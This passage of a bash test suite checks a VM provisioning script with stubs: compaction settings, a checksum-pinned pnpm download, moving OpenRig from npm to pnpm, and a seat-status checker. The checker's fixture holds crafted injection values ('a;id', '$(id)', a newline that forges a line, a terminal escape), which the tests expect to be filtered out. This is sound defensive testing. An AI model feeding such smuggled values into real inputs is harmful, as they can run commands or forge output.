expect "tmux block, a link at the path: still the link" '^link$' <([ -L "$TETC" ] && echo link)
rm -f "$TETC"
{ head -n 1 "$TCONF"; echo 'set -s set-clipboard on'; } >"$TETC"
ps_tmux
expect "tmux block, an old omarig file: replaced" '^set -s set-clipboard external$' "$TETC"
expect "tmux block, an old omarig file: says so" '^==> tmux: '

echo "User provisioning output (vm/provision-user.sh, static)"
# OMARIG-59: setup ends without the VM's SSH key; the key is still generated.
expect "provision-user.sh still generates the VM's key" '^  ssh-keygen -q -t ed25519 .*-f "\$\{key\}"$' "$REPO_ROOT/vm/provision-user.sh"
expect_not "provision-user.sh prints no public key" '\.pub|public SSH key' "$REPO_ROOT/vm/provision-user.sh"
expect "provision-user.sh ends with the done line" '^echo "==> User provisioning done"$' <(grep -Ev '^[[:space:]]*(#|$)' "$REPO_ROOT/vm/provision-user.sh" | tail -n 1)

echo "Seat compaction provisioning (vm/provision-user.sh, stubbed rig)"
# The compaction block of provision-user.sh. The rig stub keeps `rig config` values in files under
# $RCFG (OpenRig's defaults when there is none: false, 80) and logs every call; GET_FAIL makes
# `rig config get` fail.
RCFG="$WORK/rigcfg"
sed -n '/^# Claude seats compact at SEAT_COMPACT_PERCENT/,/^# ── Daemon autostart/p' "$REPO_ROOT/vm/provision-user.sh" >"$WORK/compact-block.sh"
expect "the block was found in provision-user.sh" 'policies\.claude_compaction' "$WORK/compact-block.sh"
stub rig "echo \"rig \$*\" >> '$CALLS'
[ \"\$1\" = config ] || exit 0
case \"\$2\" in
  get) [ -z \"\${GET_FAIL:-}\" ] || { echo 'error' >&2; exit 1; }
    if [ -f '$RCFG/'\"\$3\" ]; then cat '$RCFG/'\"\$3\"
    else case \"\$3\" in *.enabled) echo false ;; *.threshold_percent) echo 80 ;; esac; fi ;;
  set) printf '%s\n' \"\$4\" > '$RCFG/'\"\$3\" ;;
esac"
# pc <vm.env line>: run the block with that vm.env line; output in $OUT, calls in $CALLS
pc() {
  : >"$CALLS"
  printf '%s\n' "$1" >"$WORK/compact-vm.env"
  PATH="$WORK/bin:/usr/bin:/bin" bash -c "set -euo pipefail; . '$WORK/compact-vm.env'; . '$WORK/compact-block.sh'" >"$OUT" 2>&1
  echo "exit=$?" >>"$OUT"
  [ "$VERBOSE" = 1 ] && { echo "--- compaction block: $1"; cat "$OUT" "$CALLS"; }
  return 0
}
mkdir -p "$RCFG"
pc "SEAT_COMPACT_PERCENT='0'"
expect "0: runs" '^exit=0$'
expect_not "0: no rig config call at all" '.' "$CALLS"
pc "SEAT_COMPACT_PERCENT='40'"
expect "40: runs" '^exit=0$'
expect "40: threshold set" '^rig config set policies\.claude_compaction\.threshold_percent 40$' "$CALLS"
expect "40: switched on" '^rig config set policies\.claude_compaction\.enabled true$' "$CALLS"
expect "40: the threshold comes before switching on" 'threshold_percent' <(grep ' set ' "$CALLS" | head -n 1)
expect_not "40: no output" '.' <(grep -v '^exit=' "$OUT")
pc "SEAT_COMPACT_PERCENT='40'"
expect "second run: runs" '^exit=0$'
expect_not "second run: nothing set (idempotent)" ' set ' "$CALLS"
expect "second run: both keys read" 'config get policies\.claude_compaction\.enabled' "$CALLS"
pc "SEAT_COMPACT_PERCENT='55'"
expect "55: the threshold changes" '^rig config set policies\.claude_compaction\.threshold_percent 55$' "$CALLS"
expect_not "55: enabled is already true, not set again" 'set policies\.claude_compaction\.enabled' "$CALLS"
printf 'false\n' >"$RCFG/policies.claude_compaction.enabled"
pc "SEAT_COMPACT_PERCENT='55'"
expect "switched off by hand: switched on again" '^rig config set policies\.claude_compaction\.enabled true$' "$CALLS"
expect_not "switched off by hand: the threshold stays" 'set policies\.claude_compaction\.threshold' "$CALLS"
pc "SEAT_COMPACT_PERCENT='0'"
expect_not "back to 0: no rig config call" '.' "$CALLS"
expect "back to 0: OpenRig keeps what it had" '^true$' "$RCFG/policies.claude_compaction.enabled"
pc "OPEN_IN='herdr'"
expect "an older vm.env without the setting: the default 70" '^rig config set policies\.claude_compaction\.threshold_percent 70$' "$CALLS"
rm -f "$RCFG"/*
pc "SEAT_COMPACT_PERCENT='70'"
expect "70: threshold set, then switched on" '^rig config set policies\.claude_compaction\.threshold_percent 70 rig config set policies\.claude_compaction\.enabled true $' <(grep ' set ' "$CALLS" | tr '\n' ' ')
pc "SEAT_COMPACT_PERCENT='70'"
expect_not "70, second run: nothing set" ' set ' "$CALLS"
rm -f "$RCFG"/*
GET_FAIL=1 pc "SEAT_COMPACT_PERCENT='40'"
expect "rig config get fails: provisioning goes on" '^exit=0$'
expect "rig config get fails: both keys set" '^rig config set policies\.claude_compaction\.enabled true$' "$CALLS"

echo "OpenRig with pnpm, and the move from npm (vm/provision-user.sh, stubbed pnpm, npm, mise; OMARIG-74)"
# The pnpm and OpenRig blocks of provision-user.sh against stubs in their own bin directory: pnpm
# keeps its global list in $PN/ls.json (the shape pnpm 12 prints) and `add -g` installs a rig into
# ~/.local/bin that answers $RIG_ANSWER (default: the version added); PNPM_ADD_FAIL makes add
# fail. npm's copy is $PN/node/lib/node_modules/@openrig/cli, which `npm uninstall -g` removes.
# The pnpm stub also comes as pnpm's release: curl serves $PN/rel/<file> (CURL_FAIL: fails),
# uname -m answers $UNAME_M (default x86_64).
PN="$WORK/pnpm-case"
sed -n '/^# ── pnpm (pinned/,/^# ── Claude Code/p' "$REPO_ROOT/vm/provision-user.sh" >"$WORK/pnpm-block.sh"
sed -n '/^# Stable path to OpenRig/,/^# ── Web UI/p' "$REPO_ROOT/vm/provision-user.sh" >"$WORK/specs-block.sh"
sed -n '/^# ── pnpm keeps its own version/,/^# ── mise/p' "$REPO_ROOT/vm/provision-user.sh" >"$WORK/pmof-block.sh"
expect "the pnpm block was found in provision-user.sh" 'pnpm add -g --allow-build=@openrig/cli' "$WORK/pnpm-block.sh"
expect "the specs link block was found" 'openrig-specs' "$WORK/specs-block.sh"
expect "the .bashrc pnpm block was found (A40)" 'omarig-vm pnpm' "$WORK/pmof-block.sh"
mkdir -p "$PN/bin" "$PN/rel"
# pn_stub <name> <body>: a stub in the case's own bin directory (the suite's mise stub stays).
pn_stub() { printf '#!/bin/sh\n%s\n' "$2" >"$PN/bin/$1"; chmod +x "$PN/bin/$1"; }
pn_stub mise "echo \"mise \$*\" >> '$CALLS'
[ \"\$1\" = where ] && echo '$PN/node'
exit 0"
pn_stub npm "echo \"npm \$*\" >> '$CALLS'
[ \"\$1\" = uninstall ] && rm -rf '$PN/node/lib/node_modules/@openrig/cli'
exit 0"
pn_stub pnpm "echo \"pnpm \$*\" >> '$CALLS'
case \"\$1\" in
  ls) [ -z \"\${PNPM_LS_FAIL:-}\" ] || exit 1; cat '$PN/ls.json' ;;
  add) [ -z \"\${PNPM_ADD_FAIL:-}\" ] || { echo 'ERR_PNPM_FETCH_404' >&2; exit 1; }
    for a in \"\$@\"; do v=\${a#@openrig/cli@}; done
    mkdir -p '$PN/pkg/daemon/specs' \"\$HOME/.local/bin\"
    printf '[{\"path\":\"g\",\"dependencies\":{\"@openrig/cli\":{\"version\":\"%s\",\"path\":\"%s\"}}}]\n' \"\$v\" '$PN/pkg' >'$PN/ls.json'
    printf '#!/bin/sh\necho \"%s (b69cc929)\"\n' \"\${RIG_ANSWER:-\$v}\" >\"\$HOME/.local/bin/rig\"; chmod +x \"\$HOME/.local/bin/rig\" ;;
esac
exit 0"
pn_stub curl "echo \"curl \$*\" >> '$CALLS'
[ -z \"\${CURL_FAIL:-}\" ] || { echo 'curl: (6) Could not resolve host' >&2; exit 6; }
while [ \$# -gt 0 ]; do case \"\$1\" in -o) o=\$2; shift ;; https://*) u=\$1 ;; esac; shift; done
cp \"\${PN_REL:-$PN/rel}/\${u##*/}\" \"\$o\""
pn_stub uname "echo \"\${UNAME_M:-x86_64}\""
pn_stub systemctl "[ -n \"\${DAEMON_ACTIVE:-}\" ]"
# The releases: pnpm (this stub) and dist/ at the archive's root, as in pnpm's own; an empty one.
mkdir -p "$PN/relsrc/dist" "$PN/relempty/dist" "$PN/rel-nobin"
cp "$PN/bin/pnpm" "$PN/relsrc/pnpm"
echo dist >"$PN/relsrc/dist/x.js"
tar -czf "$PN/rel/pnpm-linux-x64.tar.gz" -C "$PN/relsrc" pnpm dist
tar -czf "$PN/rel/pnpm-linux-arm64.tar.gz" -C "$PN/relsrc" dist pnpm
tar -czf "$PN/rel-nobin/pnpm-linux-x64.tar.gz" -C "$PN/relempty" dist
PN_X64=$(sha256sum "$PN/rel/pnpm-linux-x64.tar.gz" | cut -d' ' -f1)
PN_ARM64=$(sha256sum "$PN/rel/pnpm-linux-arm64.tar.gz" | cut -d' ' -f1)
PN_NOBIN=$(sha256sum "$PN/rel-nobin/pnpm-linux-x64.tar.gz" | cut -d' ' -f1)
# pn_fresh: a VM without OpenRig.
pn_fresh() { rm -rf "${PN:?}/home" "$PN/node" "$PN/pkg"; mkdir -p "$PN/home/.local/bin"; printf '[{"path":"g","private":true,"dependencies":{}}]\n' >"$PN/ls.json"; }
# pn_npm: a VM with an earlier omarig's npm copy of OpenRig.
pn_npm() { pn_fresh; mkdir -p "$PN/node/lib/node_modules/@openrig/cli"; echo '{"version":"0.7.13"}' >"$PN/node/lib/node_modules/@openrig/cli/package.json"; }
# pp: run the block (OpenRig 0.7.13, pnpm $PN_VER or 12.29.0, the pins $PN_SHA_X64/$PN_SHA_ARM64 or
# the stub releases' own) with ~/.local/bin first on the PATH, as provision-user.sh has it; output
# in $OUT with rig_changed, calls in $CALLS.
pp() {
  : >"$CALLS"
  HOME="$PN/home" PATH="$PN/home/.local/bin:$PN/bin:/usr/bin:/bin" bash -c "set -euo pipefail
    NODE_VERSION=24.22.3 OPENRIG_VERSION=0.7.13 PNPM_VERSION=${PN_VER:-12.29.0}
    PNPM_SHA256_X64=${PN_SHA_X64:-$PN_X64} PNPM_SHA256_ARM64=${PN_SHA_ARM64:-$PN_ARM64}
    . '$WORK/pnpm-block.sh'; echo rig_changed=\$rig_changed" >"$OUT" 2>&1
  echo "exit=$?" >>"$OUT"
  [ "$VERBOSE" = 1 ] && { echo "--- pnpm block"; cat "$OUT" "$CALLS"; }
  return 0
}
PNS="$PN/home/.local/share/omarig/pnpm"
pn_fresh; pp
expect "fresh VM: runs" '^exit=0$'
expect "fresh VM: pnpm from its GitHub release, pinned (A39)" '^curl -fsSL --connect-timeout 15 --retry 3 -o .* https://github\.com/pnpm/pnpm/releases/download/v12\.29\.0/pnpm-linux-x64\.tar\.gz$' "$CALLS"
expect_not "fresh VM: pnpm not through mise" '^mise use' "$CALLS"
expect "fresh VM: pnpm unpacked into omarig's folder, the archive's dist/ beside it" '^ok$' <([ -x "$PNS/12.29.0/pnpm" ] && [ -f "$PNS/12.29.0/dist/x.js" ] && echo ok)
expect "fresh VM: ~/.local/bin/pnpm links to it" "^$PNS/12\\.29\\.0/pnpm\$" <(readlink "$PN/home/.local/bin/pnpm")
expect "fresh VM: the archive's checksum is noted beside it" "^$PN_X64\$" "$PNS/12.29.0/.sha256"
expect "fresh VM: no download left behind" '^0$' <(find "$PNS" -name '.download*' | wc -l | tr -d ' ')
expect "fresh VM: global commands into ~/.local/bin" "^pnpm config set --global global-bin-dir $PN/home/\\.local/bin\$" "$CALLS"
expect "fresh VM: a project can't swap in another pnpm (A40)" '^pnpm config set --global pm-on-fail ignore$' "$CALLS"
expect "fresh VM: OpenRig with exactly these arguments" '^pnpm add -g --allow-build=@openrig/cli @openrig/cli@0\.7\.13$' "$CALLS"
expect "fresh VM: pnpm before OpenRig" '^curl ' <(grep -E '^curl|pnpm add' "$CALLS" | head -n 1)
expect_not "fresh VM: npm never called" '^npm ' "$CALLS"
expect_not "fresh VM: nothing to reshim" 'mise reshim' "$CALLS"
expect "fresh VM: the daemon is due a restart (if it runs)" '^rig_changed=1$'
pp
expect "second run: runs" '^exit=0$'
expect_not "second run: pnpm not downloaded again" '^curl ' "$CALLS"
expect "second run: says it is present" '==> @openrig/cli 0\.7\.13 present'
expect_not "second run: nothing installed" 'pnpm add' "$CALLS"
expect_not "second run: npm never called" '^npm ' "$CALLS"
expect "second run: no restart" '^rig_changed=0$'
echo 0000 >"$PNS/12.29.0/.sha256"; pp
expect "a folder from another archive: downloaded again" '^curl ' "$CALLS"
expect "a folder from another archive: noted again" "^$PN_X64\$" "$PNS/12.29.0/.sha256"
rm -f "$PNS/12.29.0/pnpm"; pp
expect "a folder without the binary: downloaded again" '^curl ' "$CALLS"
pn_npm; PN_SHA_X64=0000000000000000000000000000000000000000000000000000000000000000 pp
expect "checksum mismatch: setup stops (A39)" '^exit=1$'
expect "checksum mismatch: one line with both sums" "^pnpm 12\\.29\\.0 \\(x64\\): the download's sha256 is $PN_X64, versions\\.env pins 0{64}; nothing installed\$"
expect "checksum mismatch: nothing unpacked or linked" '^none$' <([ -e "$PNS/12.29.0" ] || [ -L "$PN/home/.local/bin/pnpm" ] || echo none)
expect "checksum mismatch: no download left behind" '^0$' <(find "$PNS" -mindepth 1 | wc -l | tr -d ' ')
expect_not "checksum mismatch: no pnpm call, no OpenRig install" '^pnpm ' "$CALLS"
expect "checksum mismatch: the npm copy stays" '^kept$' <([ -f "$PN/node/lib/node_modules/@openrig/cli/package.json" ] && echo kept)
pn_fresh; pp; PN_SHA_X64=1111111111111111111111111111111111111111111111111111111111111111 pp
expect "a new pin, the old archive: setup stops" '^exit=1$'
expect "a new pin, the old archive: the installed pnpm stays" "^$PN_X64\$" "$PNS/12.29.0/.sha256"
pn_fresh; CURL_FAIL=1 pp
expect "download fails: setup stops" '^exit=1$'
expect "download fails: one line that names the fix" "^pnpm 12\\.29\\.0 could not be downloaded from GitHub; check the VM's network and run omarig setup again\$"
expect "download fails: nothing left behind" '^0$' <(find "$PNS" -mindepth 1 | wc -l | tr -d ' ')
pn_fresh; PN_REL="$PN/rel-nobin" PN_SHA_X64=$PN_NOBIN pp
expect "an archive without pnpm: setup stops" '^exit=1$'
expect "an archive without pnpm: says so" '^pnpm 12\.29\.0: the archive holds no pnpm binary$'
expect "an archive without pnpm: nothing installed" '^none$' <([ -e "$PNS/12.29.0" ] || echo none)
pn_fresh; UNAME_M=aarch64 pp
expect "arm64 VM: runs" '^exit=0$'
expect "arm64 VM: the arm64 archive, against its own pin" 'releases/download/v12\.29\.0/pnpm-linux-arm64\.tar\.gz$' "$CALLS"
expect "arm64 VM: noted with the arm64 sum" "^$PN_ARM64\$" "$PNS/12.29.0/.sha256"
pn_fresh; UNAME_M=riscv64 pp
expect "another architecture: setup stops" '^exit=1$'
expect "another architecture: one line" '^pnpm has no Linux release for riscv64; omarig supports x86_64 and aarch64$'
expect_not "another architecture: nothing downloaded" '^curl ' "$CALLS"
pn_fresh; pp; PN_VER=12.30.0 pp
expect "pnpm bump: the new release" 'releases/download/v12\.30\.0/pnpm-linux-x64\.tar\.gz$' "$CALLS"
expect "pnpm bump: linked" "^$PNS/12\\.30\\.0/pnpm\$" <(readlink "$PN/home/.local/bin/pnpm")
expect "pnpm bump: the old version is removed" '^gone$' <([ -e "$PNS/12.29.0" ] || echo gone)
pn_npm; pp
expect "npm copy: runs" '^exit=0$'
expect "npm copy: removed with npm, after the pnpm install" 'pnpm add -g.*npm uninstall -g --no-fund --no-audit @openrig/cli.*mise reshim' <(tr '\n' ' ' <"$CALLS")
expect "npm copy: gone" '^gone$' <([ -e "$PN/node/lib/node_modules/@openrig/cli" ] || echo gone)
expect "npm copy: says so" 'Removing the npm copy of OpenRig'
expect "npm copy: restart due" '^rig_changed=1$'
pp
expect_not "after the move, a second run: no npm, no install" '^npm |pnpm add' "$CALLS"
expect "after the move, a second run: no restart" '^rig_changed=0$'
pn_npm; PNPM_ADD_FAIL=1 pp
expect "pnpm install fails: setup stops" '^exit=1$'
expect "pnpm install fails: the npm copy stays" '^kept$' <([ -f "$PN/node/lib/node_modules/@openrig/cli/package.json" ] && echo kept)
expect_not "pnpm install fails: npm not called" '^npm ' "$CALLS"
pn_npm; RIG_ANSWER=0.7.12 pp
expect "pnpm's rig answers another version: the npm copy stays" '^kept$' <([ -f "$PN/node/lib/node_modules/@openrig/cli/package.json" ] && echo kept)
expect "pnpm's rig answers another version: a note" "note: kept the npm copy of OpenRig: pnpm's rig answers '0\\.7\\.12"
expect_not "pnpm's rig answers another version: npm not called" '^npm ' "$CALLS"
pn_npm; RIG_ANSWER=0.7.130 pp
expect "a version that only starts with the pin: the npm copy stays" '^kept$' <([ -f "$PN/node/lib/node_modules/@openrig/cli/package.json" ] && echo kept)
pn_fresh; pp
sed -i.bak 's/"version":"0.7.13"/"version":"0.7.12"/' "$PN/ls.json"
pp
expect "version bump: installed again with pnpm" '^pnpm add -g --allow-build=@openrig/cli @openrig/cli@0\.7\.13$' "$CALLS"
expect "version bump: the old version is named" 'present: 0\.7\.12'
expect_not "version bump: no npm" '^npm ' "$CALLS"
expect "version bump: restart due" '^rig_changed=1$'
expect "the daemon restarts for a new OpenRig too" '"\$\{rig_changed\}" = 1' "$REPO_ROOT/vm/provision-user.sh"
expect "the daemon unit runs pnpm's rig" '^ExecStart=-%h/\.local/bin/rig start --last$' "$REPO_ROOT/vm/openrig-daemon.service"
expect "the daemon unit stops with pnpm's rig" '^ExecStop=%h/\.local/bin/rig daemon stop$' "$REPO_ROOT/vm/openrig-daemon.service"
expect "the daemon unit and its seats keep pnpm's version (A40)" '^Environment=pnpm_config_pm_on_fail=ignore$' "$REPO_ROOT/vm/openrig-daemon.service"
expect "the pins reach the VM: all checked before anything runs" '"\$\{PNPM_SHA256_X64:\?\}" "\$\{PNPM_SHA256_ARM64:\?\}"' "$REPO_ROOT/vm/provision-user.sh"
expect "versions.env pins pnpm's x64 archive (GitHub's digest)" '^PNPM_SHA256_X64=a53b536f534d100d1b1d7e7409495910bd52b2014a73156ae1dd463db8b61eaf$' "$REPO_ROOT/versions.env"
expect "versions.env pins pnpm's arm64 archive (GitHub's digest)" '^PNPM_SHA256_ARM64=62da1af9a1f23233c9871b5501cfc5ba380d985f9e584018871314d7359780e2$' "$REPO_ROOT/versions.env"
# pmof <bashrc>: the ~/.bashrc pnpm block with that ~/.bashrc; then what a shell from it exports.
pmof() {
  rm -rf "$PN/rc"; mkdir -p "$PN/rc"
  [ -z "$1" ] || printf '%s\n' "$1" >"$PN/rc/.bashrc"
  HOME="$PN/rc" PATH="$PN/bin:/usr/bin:/bin" bash -c "set -euo pipefail; . '$WORK/pmof-block.sh'
    echo \"script=\${pnpm_config_pm_on_fail:-unset} note=\$pnpm_note\"" >"$OUT" 2>&1
  echo "exit=$?" >>"$OUT"
  HOME="$PN/rc" env -u pnpm_config_pm_on_fail bash -c ". '$PN/rc/.bashrc'; echo \"shell=\${pnpm_config_pm_on_fail:-unset}\"" >>"$OUT" 2>&1
}
pmof "case \$- in *i*) ;; *) return ;; esac
echo interactive-only"
expect ".bashrc pnpm block: runs (A40)" '^exit=0$'
expect ".bashrc pnpm block: provisioning's own pnpm calls keep the version" '^script=ignore '
expect ".bashrc pnpm block, no daemon running (a new VM): no note" ' note=0$'
expect ".bashrc pnpm block: every shell keeps the version, ssh commands too" '^shell=ignore$'
expect ".bashrc pnpm block: at the top, before the interactive check" '^# >>> omarig-vm pnpm >>>$' <(head -n 1 "$PN/rc/.bashrc")
expect ".bashrc pnpm block: the user's lines stay" '^echo interactive-only$' "$PN/rc/.bashrc"
cp "$PN/rc/.bashrc" "$WORK/bashrc-once"
HOME="$PN/rc" PATH="$PN/bin:/usr/bin:/bin" DAEMON_ACTIVE=1 bash -c "set -euo pipefail; . '$WORK/pmof-block.sh'; echo note=\$pnpm_note" >"$OUT" 2>&1
expect ".bashrc pnpm block, a second run with the daemon running: no note" '^note=0$'
expect ".bashrc pnpm block: a second run changes nothing" '^same$' <(cmp -s "$PN/rc/.bashrc" "$WORK/bashrc-once" && echo same)
expect_not ".bashrc pnpm block: a second run says nothing" 'adding' "$OUT"
pmof ""
expect ".bashrc pnpm block: no ~/.bashrc yet" '^shell=ignore$'
DAEMON_ACTIVE=1 pmof "echo old"
expect ".bashrc pnpm block added while the daemon runs: note due" ' note=1$'
sed -n '/^if \[\[ "\${pnpm_note}" = 1 \]\]; then/,/^fi/p' "$REPO_ROOT/vm/provision-user.sh" >"$WORK/pmof-note.sh"
pnpm_note=1 bash -c ". '$WORK/pmof-note.sh'" >"$OUT" 2>&1
expect "setup names the exact command for running seats (A40)" '^note: seats that were already running get pnpm.s pinned-version setting \(A40\) after: omarig down && omarig up$'
pnpm_note=0 bash -c ". '$WORK/pmof-note.sh'" >"$OUT" 2>&1
expect_not "no note when nothing was added" 'note:'
expect "the .bashrc pnpm block comes before omarig's first pnpm call" '^ok$' <(awk '/^marker="# >>> omarig-vm pnpm/{m=NR} /^pnpm config set/{p=NR; exit} END{if (m && p && m < p) print "ok"}' "$REPO_ROOT/vm/provision-user.sh")
# ps_specs: the specs link block; the link in $OUT.
ps_specs() {
  HOME="$PN/home" PATH="$PN/bin:/usr/bin:/bin" bash -c "set -euo pipefail; . '$WORK/specs-block.sh'
    readlink \"\$HOME/.local/share/omarig/openrig-specs\"" >"$OUT" 2>&1
  echo "exit=$?" >>"$OUT"
}
pn_fresh; pp; ps_specs
expect "specs link: points into pnpm's package directory" "^$PN/pkg/daemon/specs\$"
pn_fresh; ps_specs
expect "specs link without OpenRig: one line" '^OpenRig is not installed with pnpm \(pnpm ls -g\)$'
expect "specs link without OpenRig: stops" '^exit=1$'
pn_fresh; pp; PNPM_LS_FAIL=1 ps_specs
expect "specs link, pnpm ls fails: the same line" '^OpenRig is not installed with pnpm \(pnpm ls -g\)$'
expect "specs link, pnpm ls fails: stops" '^exit=1$'
# ui-labels finds the bundle through pnpm (openrig_package_dir).
pn_fresh; pp
mkdir -p "$PN/pkg/ui/dist/assets"
printf '%s' 'x("Open in cmux")' >"$PN/pkg/ui/dist/assets/index-abc.js"
HPATH="$PN/bin:/usr/bin:/bin" h ui-labels herdr
expect "ui-labels: labels pnpm's bundle" 'web UI buttons labelled for herdr'
expect "ui-labels: the bundle carries the new label" '"Open in herdr"' "$PN/pkg/ui/dist/assets/index-abc.js"
expect "ui-labels: the original is kept next to it" 'Open in cmux' "$PN/pkg/ui/dist/assets/index-abc.js.omarig-orig"
expect_not "ui-labels: no npm" '^npm ' "$CALLS"
cp "$PN/pkg/ui/dist/assets/index-abc.js" "$WORK/bundle-once"
HPATH="$PN/bin:/usr/bin:/bin" h ui-labels herdr
expect "ui-labels: a second run changes nothing" '^same$' <(cmp -s "$PN/pkg/ui/dist/assets/index-abc.js" "$WORK/bundle-once" && echo same)
for ans in '[{"path":"g","dependencies":{}}]' '[]' 'not json' '{"dependencies":{"@openrig/cli":{"path":"/"}}}' '[{"dependencies":{"@openrig/cli":{"path":"/nonexistent"}}}]'; do
  printf '%s\n' "$ans" >"$PN/ls.json"
  HPATH="$PN/bin:/usr/bin:/bin" h ui-labels herdr
  expect "ui-labels, pnpm answers '${ans:0:24}': one line" 'OpenRig is not installed \(pnpm ls -g lists no @openrig/cli\)'
  expect "ui-labels, pnpm answers '${ans:0:24}': exit 1" '^exit=1$'
done
# The rule (AGENTS.md): omarig installs and asks with pnpm; the migration's npm uninstall is the
# one npm command left in what ships.
grep -rnE '(^|[;&|(]|[[:space:]])npm[[:space:]]+[a-z-]' "$REPO_ROOT"/vm "$REPO_ROOT"/lib "$REPO_ROOT"/bin "$REPO_ROOT"/host "$REPO_ROOT"/install.sh \
  | grep -vE ':[0-9]+:[[:space:]]*#' | grep -vE 'echo ' >"$WORK/npm-calls" || true
expect "npm in vm/ lib/ bin/ host/: only the migration's uninstall" '^1$' <(wc -l <"$WORK/npm-calls" | tr -d ' ')
expect "npm in vm/ lib/ bin/ host/: that one is npm uninstall -g @openrig/cli" 'provision-user\.sh:[0-9]+: +npm uninstall -g --no-fund --no-audit @openrig/cli$' "$WORK/npm-calls"

echo "compact-check (A28)"
# A rig stub that answers from files in $CC: config-<key>, ps.json for `rig ps --nodes`, status-<seat>
# for `rig seat status`; PS_FAIL makes `rig ps` fail like a stopped daemon, SLOW makes `rig seat status`
# hang, SLOW_CONFIG `rig config get`. Like OpenRig 0.7.13 outside a seat (over SSH), `rig ps --nodes` without -A or --rig is refused.
CC="$WORK/cc"
mkdir -p "$CC"
stub rig "echo \"rig \$*\" >> '$CALLS'
case \"\$1 \$2\" in
  'config get') [ -z \"\${SLOW_CONFIG:-}\" ] || exec sleep 5; cat '$CC/config-'\"\$3\" 2>/dev/null ;;
  'ps --nodes') case \" \$* \" in *' -A '*|*' --rig '*) ;; *) echo 'rig ps --nodes: no target'; exit 1 ;; esac
    [ -z \"\${PS_FAIL:-}\" ] || { echo 'daemon not reachable' >&2; exit 1; }; cat '$CC/ps.json' ;;
  'seat status') [ -z \"\${SLOW:-}\" ] || exec sleep 5; cat '$CC/status-'\"\$3\" 2>/dev/null || exit 1 ;;
esac"
printf 'true\n' >"$CC/config-policies.claude_compaction.enabled"
printf '40\n' >"$CC/config-policies.claude_compaction.threshold_percent"
# node <name> <runtime> <contextUsage JSON>: one entry of rig ps --nodes
node() { printf '{"canonicalSessionName":%s,"runtime":"%s","contextUsage":%s}' "$1" "$2" "$3"; }
# known <percent> <fresh>: a contextUsage with a known value
known() { printf '{"availability":"known","usedPercentage":%s,"fresh":%s}' "$1" "$2"; }
{
  printf '{"entries":['
  node '"lead@team"' claude-code "$(known 61 true)"; printf ','
  node '"idle@team"' claude-code "$(known 12 false)"; printf ','
  node '"frac@team"' claude-code "$(known 12.7 true)"; printf ','
  node '"nofresh@team"' claude-code '{"availability":"known","usedPercentage":5}'; printf ','
  node '"codex@team"' codex "$(known 90 true)"; printf ','
  node '"unknown@team"' claude-code '{"availability":"unknown","usedPercentage":50,"fresh":true}'; printf ','
  node '"nousage@team"' claude-code null; printf ','
  node '"over@team"' claude-code "$(known 101 true)"; printf ','
  node '"neg@team"' claude-code "$(known -5 true)"; printf ','
  node '"str@team"' claude-code "$(known '"50"' true)"; printf ','
  node '"bool@team"' claude-code "$(known true true)"; printf ','
  node '"a;id@team"' claude-code "$(known 50 true)"; printf ','
  node '"$(id)@team"' claude-code "$(known 50 true)"; printf ','
  node '"nl@team\nseat evil@team 99 fresh"' claude-code "$(known 50 true)"; printf ','
  node '"esc\u001b]0;x\u0007@team"' claude-code "$(known 50 true)"; printf ','
  node '"noat-team"' claude-code "$(known 50 true)"; printf ','
  node "\"$(head -c 201 /dev/zero | tr '\0' a)@t\"" claude-code "$(known 50 true)"; printf ','
  node 42 claude-code "$(known 50 true)"; printf ','
  printf '"not an object"'
  printf ']}\n'
} >"$CC/ps.json"
printf '{"terminalPolicy":{"rules":{"self":{"compaction":"deny"},"openrig":{"compaction":"deny"},"peer":{"compaction":"named helpers only"}}}}' >"$CC/status-lead@team"
printf '{"terminalPolicy":{"rules":{"self":{"compaction":"allow"},"openrig":{"compaction":"allow"},"peer":{"compaction":"deny"}}}}' >"$CC/status-idle@team"
printf 'not json' >"$CC/status-frac@team"
printf '{"terminalPolicy":{"rules":["deny"]}}' >"$CC/status-nofresh@team"
h compact-check
expect "runs" '^exit=0$'
expect "settings" '^setting enabled true$'
expect "threshold" '^setting threshold 40$'
expect "a fresh Claude seat" '^seat lead@team 61 fresh$'
expect "a stale sample says so" '^seat idle@team 12 stale$'
expect "a fraction is cut to a whole number" '^seat frac@team 12 fresh$'
expect "no fresh flag: stale" '^seat nofresh@team 5 stale$'
expect_not "other runtimes, unknown or missing usage: no line" 'codex@|unknown@|nousage@'
expect_not "out of range, a string or a bool: no line" 'over@|neg@|str@|bool@'
expect_not "names that aren't <member>@<rig>: no line" 'a;id|\$\(id\)|nl@|evil|esc|noat|aaaa'
expect "only fixed-shape lines" '^0$' <(grep -cvE '^(setting (enabled|threshold) [a-z0-9]+|seat [A-Za-z0-9._@-]+ [0-9]+ (fresh|stale)|policy [A-Za-z0-9._@-]+ (peer|openrig) (deny|helpers)|exit=[0-9]+)$' "$OUT")
expect "peers limited to helpers" '^policy lead@team peer helpers$'
expect "OpenRig denied" '^policy lead@team openrig deny$'
expect "peers denied" '^policy idle@team peer deny$'
expect_not "a self rule or allow: no line" 'self|allow|policy idle@team openrig'
expect_not "a broken seat status: skipped" 'policy (frac|nofresh)@'
expect "every rig and the kernel (-A)" '^rig ps --nodes -A --json ' "$CALLS"
expect "seat status only for listed Claude seats" '^rig seat status lead@team --json$' "$CALLS"
expect_not "no seat status for dropped seats" 'seat status (codex|a;id|over)' "$CALLS"
printf 'yes\n' >"$CC/config-policies.claude_compaction.enabled"
printf '0\n' >"$CC/config-policies.claude_compaction.threshold_percent"
h compact-check
expect_not "settings out of shape: dropped" '^setting'
printf '040\n' >"$CC/config-policies.claude_compaction.threshold_percent"
h compact-check
expect_not "a threshold with a leading zero: dropped" '^setting threshold'
printf 'true\n' >"$CC/config-policies.claude_compaction.enabled"
printf '40\n' >"$CC/config-policies.claude_compaction.threshold_percent"
{ printf '{"entries":['; for i in $(seq 1 250); do [ "$i" = 1 ] || printf ','; node "\"s$i@team\"" claude-code "$(known 10 true)"; done; printf ']}\n'; } >"$CC/ps.json"
h compact-check
expect "250 Claude seats: 200 lines" '^200$' <(grep -c '^seat ' "$OUT")
expect "250 Claude seats: 200 status reads" '^200$' <(grep -c 'seat status' "$CALLS")
printf '{"entries": [' >"$CC/ps.json"
h compact-check
expect "invalid JSON: fails" '^exit=1$'
expect "invalid JSON: says so" 'rig ps --nodes returned no JSON'
expect_not "invalid JSON: no seat line, no traceback" '^seat|Traceback'
printf '[]' >"$CC/ps.json"
h compact-check
expect "JSON without entries: fails" '^exit=1$'
PS_FAIL=1 h compact-check
expect "daemon down: fails" '^exit=1$'
expect "daemon down: says so" 'rig ps --nodes -A failed'
expect "daemon down: the settings still come" '^setting enabled true$'
